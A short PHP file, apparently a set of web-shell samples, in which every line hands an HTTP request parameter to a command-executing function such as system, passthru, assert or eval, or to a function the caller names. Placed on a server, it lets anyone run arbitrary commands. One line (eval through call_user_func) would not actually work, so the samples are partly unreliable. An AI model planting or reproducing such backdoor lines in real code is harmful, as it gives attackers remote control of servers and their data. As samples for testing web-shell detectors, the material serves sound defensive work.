<?php
call_user_func('system', $_GET['x']);
$cb = 'passthru';
call_user_func($cb, $_POST['cmd']);
call_user_func_array('system', array($_GET['a']));
array_map('assert', $_POST);
call_user_func('eval', $_GET['code']);
call_user_func($_POST['f'], 'whoami');
